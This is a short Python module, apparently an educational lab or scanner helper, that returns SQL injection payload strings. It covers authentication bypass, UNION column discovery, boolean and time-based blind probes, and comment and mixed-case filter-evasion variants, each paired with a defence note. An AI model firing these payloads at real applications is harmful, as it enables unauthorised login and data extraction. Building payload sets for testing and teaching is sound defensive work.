"""
SQL Injection Payload Module
Simulation mode only (NO database interaction)
Educational templates for labs and scanners
"""


def generate_sqli(db="mysql"):

    # DB-specific comments (for bypass demonstrations)
    comment_map = {
        "mysql": "-- ",
        "postgresql": "-- ",
        "mssql": "-- "
    }

    comment = comment_map.get(db, "-- ")

    payloads = [

        {
            "type": "Error-based",
            "payload": f"' OR 1=1 {comment}",
            "note": "Classic authentication bypass condition",
            "defense_note": "Prevented using parameterized queries / prepared statements"
        },

        {
            "type": "Union-based",
            "payload": f"' UNION SELECT NULL,NULL {comment}",
            "note": "Used to discover columns and extract data",
            "defense_note": "Blocked by strict query structure validation"
        },

        {
            "type": "Boolean-based Blind (concept)",
            "payload": "' AND 1=1 -- TRUE condition example",
            "note": "Used to infer data without visible errors",
            "defense_note": "Mitigated by ORM and prepared statements"
        },

        {
            "type": "Time-based Blind (concept)",
            "payload": "' AND SLEEP(5) -- delay example (string only)",
            "note": "Time delay reveals injection success",
            "defense_note": "Blocked by query timeouts and sanitization"
        },

        {
            "type": "Comment bypass",
            "payload": "admin'/**/OR/**/1=1--",
            "note": "Comment insertion bypass attempt",
            "defense_note": "WAF normalization defeats this trick"
        },

        {
            "type": "Case variation bypass",
            "payload": "' UnIoN SeLeCt NULL,NULL --",
            "note": "Mixed case to evade naive filters",
            "defense_note": "Case-insensitive parsing blocks this"
        }

    ]

    return payloads
